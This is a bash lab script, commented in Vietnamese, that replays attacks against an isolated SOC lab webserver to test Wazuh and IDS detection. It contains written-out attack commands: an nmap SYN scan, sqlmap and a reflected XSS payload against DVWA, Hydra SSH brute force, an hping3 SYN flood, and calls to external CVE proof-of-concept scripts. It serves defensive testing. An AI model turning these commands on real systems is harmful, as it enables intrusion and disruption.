#!/usr/bin/env bash
# SOC Miniature Lab — reproducible evidence collection (Kali only)
# Targets and tools are intentionally restricted to the owner's isolated lab.
set -uo pipefail

KALI_HOME="${KALI_HOME:-/home/kali}"
WEB_IP="192.168.10.10"
WEB_BASE="http://${WEB_IP}"
NAT_URL="${WEB_BASE}"
NAT_SSH="${WEB_IP}"
REPORT_ROOT="${REPORT_ROOT:-${KALI_HOME}/SOC_Evidence}"
RUN_DIR=""
MODE="menu"
ALLOW_DISRUPTIVE=0
WAIT_BETWEEN="${WAIT_BETWEEN:-12}"
SSH_USER="${SSH_USER:-hoang}"
HYDRA_WORDLIST="${HYDRA_WORDLIST:-/usr/share/wordlists/rockyou.txt}"
HYDRA_LIMIT="${HYDRA_LIMIT:-30}"
DVWA_SESSION="${DVWA_SESSION:-}"
# SQLi: gioi han thoi gian ngan, cho phep dung khi thay alert.
SQLI_MAX_SECONDS="${SQLI_MAX_SECONDS:-45}"
# Neu Kali SSH key duoc vao Wazuh va tai khoan co sudo -n, se tu dung khi alert moi xuat hien.
# Vi du: WAZUH_SSH_TARGET=hoang@192.168.30.10 ./auto_attack
WAZUH_SSH_TARGET="${WAZUH_SSH_TARGET:-}"
WAZUH_ALERT_FILE="${WAZUH_ALERT_FILE:-/var/ossec/logs/alerts/alerts.json}"
SQLI_ALERT_REGEX='SQL Injection|SQLi|2017337|2053467|2016935'
ACTIVE_PGID=""
STOP_REQUESTED=0
INTERRUPTED_CASE=0


usage() {
  cat <<'HELP'
SOC Lab Replay: Chay lai kich ban tren Kali va luu minh chung.
  bash auto_attack                   # menu lua chon
  bash auto_attack --all             # Nmap, SQLi, XSS, React2Shell, Grafana
  bash auto_attack --all --include-disruptive
                                         # them SSH, SYN Flood, PHP2Shell
  bash auto_attack --list            # danh sach
  bash auto_attack --help

Dich kiem thu mang co dinh: 192.168.10.10 (Webserver).

Cau hinh tuy chon qua environment:
  DVWA_SESSION=<PHPSESSID>    Phien DVWA cua chinh ban; khong luu cookie vao log
  SSH_USER=hoang             Tai khoan SSH lab
  HYDRA_WORDLIST=/path      Tu dien test lab; gioi han HYDRA_LIMIT=30 dong
  WAIT_BETWEEN=12           Thoi gian gian cach giua cac lan kiem thu
  SQLI_MAX_SECONDS=45       SQLMap tu dung sau toi da 45 giay (khong phai 180 giay)
  WAZUH_SSH_TARGET=hoang@192.168.30.10
                             Tuy chon: theo doi alert moi tren Wazuh qua SSH key + sudo -n

Muc 9: hien lenh EICAR de copy sang Windows (khong tu chay).
Trong khi chay: Ctrl+C de dung va quay lai menu.
Script khong thay doi ma nguon PoC, khong tu khac phuc IP trong PHP PoC,
khong chay C2/Meterpreter hoac pivot, khong yeu cau real-world targets.
HELP
}

list_cases() {
  cat <<'CASES'
----------------------------------------
 NETWORK & WEB SECURITY
----------------------------------------
 [1] Nmap Scanning
 [2] SQL Injection
 [3] Reflected XSS
 [4] SSH Brute Force
 [5] SYN Flood
----------------------------------------
 CVE SECURITY TESTING
----------------------------------------
 [6] React2Shell
 [7] Grafana Path Traversal
 [8] PHP2Shell
----------------------------------------
 ENDPOINT SECURITY
----------------------------------------
 [9] EICAR - Windows Defender
----------------------------------------
CASES
}

fail() { printf '\n[LOI] %s\n' "$*" >&2; return 1; }
require_cmd() { command -v "$1" >/dev/null 2>&1 || { fail "Chua co lenh $1"; return 1; }; }

init_run() {
  [[ -n "${RUN_DIR}" ]] && return
  umask 077
  RUN_DIR="${REPORT_ROOT}/$(date +%Y%m%d_%H%M%S)"
  mkdir -p "${RUN_DIR}"
  printf 'case\tstatus\tlog\n' > "${RUN_DIR}/summary.tsv"

  printf 'Targets: Web=%s | DVWA=%s | NAT_SSH=%s\n' "${WEB_IP}" "${NAT_URL}" "${NAT_SSH}" > "${RUN_DIR}/targets.txt"
}

record() {
  local label="$1" status="$2" path="$3"
  printf '%s\t%s\t%s\n' "${label}" "${status}" "${path}" >> "${RUN_DIR}/summary.tsv"
  case "${status}" in
    COMPLETED|FINISHED_REVIEW_RESPONSE) printf '\n[HOAN THANH] %s\n' "${label}";;
    STOPPED_BY_OPERATOR) printf '\n[DUNG] Da dung kich ban.\n';;
    STOPPED_ON_WAZUH_ALERT) printf '\n[WAZUH] Da phat hien canh bao SQLi.\n';;
    *) printf '\n[%s] %s\n' "${status}" "${label}";;
  esac
}

# Ctrl+C stops the currently active command group, but not the main menu.
stop_active() {
  STOP_REQUESTED=1
  if [[ -n "${ACTIVE_PGID}" ]]; then
    kill -TERM -- "-${ACTIVE_PGID}" 2>/dev/null || true
  fi
  :
}
trap stop_active INT

# Isolate each launched command in its own process group so even children
# (timeout, SQLMap, Python PoC, nmap) receive the stop signal together.
stop_group() {
  local pgid="$1"
  [[ -n "${pgid}" ]] || return 0
  kill -TERM -- "-${pgid}" 2>/dev/null || true
  # A graceful TERM is sufficient for normal commands. No orphaned test is
  # deliberately left behind when the menu returns.
}

# Display saved output without terminal control sequences.
show_output() {
  python3 - "$1" <<'PY_OUTPUT'
import re
import sys
from pathlib import Path

data = Path(sys.argv[1]).read_bytes()

data = re.sub(
    rb"\x1b\][^\x07\x1b]*(?:\x07|\x1b\\)", b"", data
)
data = re.sub(rb"\x1b\[[0-?]*[ -/]*[@-~]", b"", data)
data = re.sub(rb"\x1b[ -/]*[0-~]", b"", data)
data = data.replace(b"\r\n", b"\n")
data = data.replace(b"\r", b"\n")
data = re.sub(rb"[\x00-\x08\x0b-\x1f\x7f]", b"", data)

sys.stdout.buffer.write(data.rstrip(b"\n") + b"\n")
PY_OUTPUT
}

# Read a private temporary log and replace the literal session before saving.
redact_dvwa() {
  DVWA_REDACT="${DVWA_SESSION}" python3 - "$1" "$2" <<'PY_REDACT'
import os
import sys
from pathlib import Path
secret = os.environ['DVWA_REDACT'].encode()
data = Path(sys.argv[1]).read_bytes()
if secret:
    data = data.replace(secret, b'[REDACTED]')
Path(sys.argv[2]).write_bytes(data)
PY_REDACT
}

show_start() {
  printf '\n========== %s ==========\n' "$1"
  printf '\nNhan Ctrl+C de dung va quay lai menu.\n'
  printf '%s\n' '----------------------------------------'
}

run_logged() {
  local label="$1" out="$2"; shift 2
  init_run
  local pid rc=0 stopped=0 viewer='' raw="${RUN_DIR}/${out}"
  if [[ "${REDACT_DVWA:-0}" == 1 ]]; then
    raw="${RUN_DIR}/.dvwa_raw_$$.txt"
  fi
  show_start "${label}"
  STOP_REQUESTED=0
  ( cd "${KALI_HOME}" && exec setsid "$@" ) </dev/null > "${raw}" 2>&1 &
  pid=$!
  ACTIVE_PGID="${pid}"
  # DVWA output is displayed only after literal cookie redaction.
  if [[ "${raw}" == "${RUN_DIR}/${out}" ]]; then
    tail -n +1 -f --pid="${pid}" -s 0.2 "${raw}" &
    viewer=$!
  fi
  while kill -0 "${pid}" 2>/dev/null; do
    if [[ "${STOP_REQUESTED}" -eq 1 ]]; then
      stopped=1
      stop_group "${pid}"
      break
    fi
    sleep 0.2
  done
  wait "${pid}" || rc=$?
  if [[ -n "${viewer}" ]]; then
    wait "${viewer}" 2>/dev/null || true
  else
    if redact_dvwa "${raw}" "${RUN_DIR}/${out}"; then
      show_output "${RUN_DIR}/${out}"
    else
      fail 'Khong the che PHPSESSID trong log.'
      rc=1
    fi
    rm -f "${raw}"
  fi
  ACTIVE_PGID=''
  if [[ "${stopped}" -eq 1 || "${STOP_REQUESTED}" -eq 1 ]]; then
    INTERRUPTED_CASE=1
    record "${label}" 'STOPPED_BY_OPERATOR' "${out}"
  elif [[ "${rc}" -eq 0 ]]; then
    record "${label}" 'COMPLETED' "${out}"
  else
    record "${label}" "EXIT_${rc}" "${out}"
  fi
  STOP_REQUESTED=0
  return 0
}

check_target() {
  [[ "${WEB_IP}" == '192.168.10.10' ]] || return 1
  return 0
}

nmap_case() {
  require_cmd nmap || return
  # Enough ports to exercise the IDS SYN scan threshold (10 SYN / 5 seconds).
  run_logged '01_Nmap' '01_nmap.txt' \
    timeout 120 sudo -n nmap -sS -sV -Pn -p 1-100,3000,3001,18110 --max-retries 1 "${WEB_IP}"
}

# Ask once for the DVWA session when SQLi/XSS is selected. The entered value
# is displayed when entered, but redacted from evidence output.
ensure_dvwa_session() {
  if [[ -n "${DVWA_SESSION}" ]]; then
    echo '[DVWA] PHPSESSID: DA CO'
    return 0
  fi
  echo '[DVWA] PHPSESSID: CHUA NHAP'
  printf 'Nhap PHPSESSID: '
  IFS= read -r DVWA_SESSION || return 1
  if [[ -z "${DVWA_SESSION}" ]]; then
    echo '[LOI] Chua nhap PHPSESSID.' >&2
    return 1
  fi
  echo '[DVWA] PHPSESSID: DA NHAP'
}

sqli_case() {
  require_cmd sqlmap || return
  if ! ensure_dvwa_session; then
    init_run; record '02_SQLi' 'SKIPPED_NEED_DVWA_SESSION' '-'
    return
  fi
  init_run
  local out='02_sqli.txt' raw="${RUN_DIR}/.02_sqli_raw_$$.txt"
  local monitor_log="${RUN_DIR}/.02_wazuh_monitor_$$.txt"
  local attack_pid='' monitor_pid='' rc=0 detected=0 stopped_manual=0 monitor_active=0
  local max_seconds="${SQLI_MAX_SECONDS}"
  [[ "${max_seconds}" =~ ^[0-9]+$ && "${max_seconds}" -ge 5 && "${max_seconds}" -le 300 ]] || max_seconds=45

  show_start "02_SQLi"

  : > "${raw}"
  chmod 600 "${raw}"

  # Tuy chon giam sat alert Wazuh moi, khong doc lai alert cu.
  # SSH key + sudo khong mat khau la bat buoc de giam sat tu dong.
  if [[ -n "${WAZUH_SSH_TARGET}" ]] && command -v ssh >/dev/null 2>&1; then
    if ssh -o BatchMode=yes -o ConnectTimeout=3 -o StrictHostKeyChecking=accept-new \
      "${WAZUH_SSH_TARGET}" "sudo -n test -r '${WAZUH_ALERT_FILE}'" </dev/null >/dev/null 2>&1; then
      : > "${monitor_log}"
      ssh -o BatchMode=yes -o ConnectTimeout=3 "${WAZUH_SSH_TARGET}" \
        "sudo -n tail -n 0 -F '${WAZUH_ALERT_FILE}'" </dev/null > "${monitor_log}" 2>/dev/null &
      monitor_pid=$!
      monitor_active=1

      sleep 1
    else
      echo '[WAZUH] Khong doc duoc alert tu dong.'
    fi
  fi

  # timeout bao ve chung; ghi tam vao file 600 de khong in session.
  setsid timeout --signal=TERM --kill-after=3s "${max_seconds}s" \
      sqlmap -u "${NAT_URL}/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
      --cookie="PHPSESSID=${DVWA_SESSION}; security=low" \
      --batch --risk=1 --level=1 --threads=1 --timeout=8 --retries=0 \
      > "${raw}" 2>&1 &
  attack_pid=$!
  ACTIVE_PGID="${attack_pid}"
  STOP_REQUESTED=0

  while kill -0 "${attack_pid}" 2>/dev/null; do
    if [[ "${STOP_REQUESTED}" -eq 1 ]]; then
      stopped_manual=1
      stop_group "${attack_pid}"
      break
    fi
    if [[ "${monitor_active}" -eq 1 ]] && grep -Eiq "${SQLI_ALERT_REGEX}" "${monitor_log}" 2>/dev/null; then
      detected=1
      stop_group "${attack_pid}"
      break
    fi
    sleep 0.5
  done
  wait "${attack_pid}" || rc=$?
  ACTIVE_PGID=""
  STOP_REQUESTED=0
  if [[ -n "${monitor_pid}" ]]; then
    kill "${monitor_pid}" 2>/dev/null || true
    wait "${monitor_pid}" 2>/dev/null || true
  fi

  # Che cookie truoc khi dua vao file minh chung; xoa log tam.
  if [[ -f "${raw}" ]]; then
    if redact_dvwa "${raw}" "${RUN_DIR}/${out}"; then
      show_output "${RUN_DIR}/${out}"
    else
      fail 'Khong the che PHPSESSID trong log.'
      rc=1
    fi
    rm -f "${raw}"
  fi
  rm -f "${monitor_log}"
  if [[ "${detected}" -eq 1 ]]; then
    record '02_SQLi' 'STOPPED_ON_WAZUH_ALERT' "${out}"
  elif [[ "${stopped_manual}" -eq 1 ]]; then
    INTERRUPTED_CASE=1
    record '02_SQLi' 'STOPPED_BY_OPERATOR' "${out}"
  elif [[ "${rc}" -eq 124 || "${rc}" -eq 137 ]]; then
    record '02_SQLi' 'TIMEOUT_NO_CONFIRMED_ALERT' "${out}"
  else
    record '02_SQLi' "SQLMAP_EXIT_${rc}_CHECK_WAZUH" "${out}"
  fi
}

xss_case() {
  require_cmd curl || return
  if ! ensure_dvwa_session; then
    init_run; record '03_XSS' 'SKIPPED_NEED_DVWA_SESSION' '-'
    return
  fi
  local out='03_xss.txt' url="${NAT_URL}/dvwa/vulnerabilities/xss_r/"
  REDACT_DVWA=1 run_logged '03_XSS' "${out}" timeout 25 curl --silent --show-error --max-time 20 -G \
    --cookie "PHPSESSID=${DVWA_SESSION}; security=low" \
    --data-urlencode 'name=<script>alert("XSS_LAB")</script>' \
    -D - "${url}"
}

ssh_case() {
  require_cmd hydra || return
  [[ -f "${HYDRA_WORDLIST}" ]] || { fail "Khong thay wordlist: ${HYDRA_WORDLIST}"; return; }
  init_run
  local list="${RUN_DIR}/ssh_test_candidates.txt"
  head -n "${HYDRA_LIMIT}" "${HYDRA_WORDLIST}" > "${list}"
  chmod 600 "${list}"
  run_logged '04_SSH_Hydra' '04_hydra.txt' \
    timeout 120 hydra -l "${SSH_USER}" -P "${list}" -t 2 -W 2 -f "ssh://${NAT_SSH}:22"
}

dos_case() {
  require_cmd hping3 || return
  run_logged '05_SYN_Flood' '05_syn_flood.txt' timeout 30 sudo -n hping3 -S -p 80 -c 200 -i u20000 "${WEB_IP}"
}

react_case() {
  [[ -f "${KALI_HOME}/CVE-2025-55182.py" ]] || { fail 'Thieu /home/kali/CVE-2025-55182.py'; return; }
  require_cmd python3 || return
  run_logged '06_React2Shell' '06_react2shell.txt' \
    timeout 60 python3 "${KALI_HOME}/CVE-2025-55182.py" -c id "${WEB_BASE}:3000"
}

grafana_case() {
  [[ -f "${KALI_HOME}/CVE-2021-43798.py" ]] || { fail 'Thieu /home/kali/CVE-2021-43798.py'; return; }
  require_cmd python3 || return
  run_logged '07_Grafana' '07_grafana.txt' timeout 75 python3 "${KALI_HOME}/CVE-2021-43798.py" -u "${WEB_BASE}:3001"
}

php_case() {
  local p="${KALI_HOME}/CVE-2026-109618.py"
  [[ -f "${p}" ]] || { fail "Thieu ${p}"; return; }
  if ! grep -q '192\.168\.10\.10' "${p}"; then
    fail 'PHP2Shell PoC chua xac nhan duoc IP Web Server 192.168.10.10 trong script. Khong tu sua PoC.'
    return
  fi
  require_cmd python3 || return
  # External timeout only; the original PoC source and payload behavior stay untouched.
  run_logged '08_PHP2Shell' '08_php2shell.txt' timeout --signal=INT --kill-after=5s 90s python3 "${p}" --port 18110
  echo '[LUU Y] Neu dich vu PHP khong dap ung, kiem tra container p2s-pure-18110.'
}

eicar_case() {
  cat <<'EICAR'
========== 09_EICAR ==========
Chay tren PowerShell cua PC-CNTT hoac PC-Sale:

curl.exe -L https://secure.eicar.org/eicar.com.txt -o "$env:TEMP\eicar.com.txt"

Kiem tra Windows Defender, Wazuh Dashboard va Telegram.
Day la file kiem thu antivirus EICAR, khong phai malware that.
EICAR
}

run_by_id() {
  STOP_REQUESTED=0
  INTERRUPTED_CASE=0
  case "$1" in
    1) nmap_case;;
    2) sqli_case;;
    3) xss_case;;
    4) ssh_case;;
    5) dos_case;;
    6) react_case;;
    7) grafana_case;;
    8) php_case;;
    9) eicar_case;;
    *) echo 'Muc khong hop le.';;
  esac
}

finish() {
  if [[ -n "${RUN_DIR}" ]]; then
    printf '\n--- BANG TONG HOP ---\n'
    column -t -s $'\t' "${RUN_DIR}/summary.tsv" 2>/dev/null || cat "${RUN_DIR}/summary.tsv"
    printf '\n[HOAN THANH] Minh chung tai: %s\n' "${RUN_DIR}"
  fi
}

check_target || exit 2
while [[ $# -gt 0 ]]; do
  case "$1" in
    --help|-h) usage; exit 0;;
    --list) list_cases; exit 0;;
    --all) MODE='all';;
    --include-disruptive) ALLOW_DISRUPTIVE=1;;
    *) usage; exit 2;;
  esac
  shift
done

menu_loop() {
  while true; do
    printf '\n========== MINISOC LAB ==========\n'
    list_cases
    printf '[0] Thoat\nLua chon: '
    if ! read -r choice; then
      if [[ "${STOP_REQUESTED}" -eq 1 ]]; then
        STOP_REQUESTED=0
        continue
      fi
      break
    fi
    [[ "${choice}" == '0' ]] && break
    run_by_id "${choice}"
  done
}

trap finish EXIT
if [[ "${MODE}" == 'all' ]]; then
  echo 'AUTO RUN: 1, 2, 3, 6, 7.'
  for id in 1 2 3 6 7; do
    run_by_id "${id}"
    if [[ "${INTERRUPTED_CASE}" -eq 1 ]]; then
      echo '[AUTO] Ban da dung bai dang chay; quay lai menu, khong chay bai tiep theo.'
      menu_loop
      exit 0
    fi
    sleep "${WAIT_BETWEEN}"
  done
  if [[ "${ALLOW_DISRUPTIVE}" -eq 1 ]]; then
    echo 'EXTRA: SSH, SYN Flood, PHP2Shell.'
    for id in 4 5 8; do
      run_by_id "${id}"
      if [[ "${INTERRUPTED_CASE}" -eq 1 ]]; then
        echo '[AUTO] Da dung bai dang chay; quay lai menu.'
        menu_loop
        exit 0
      fi
      sleep "${WAIT_BETWEEN}"
    done
  fi
else
  menu_loop
fi
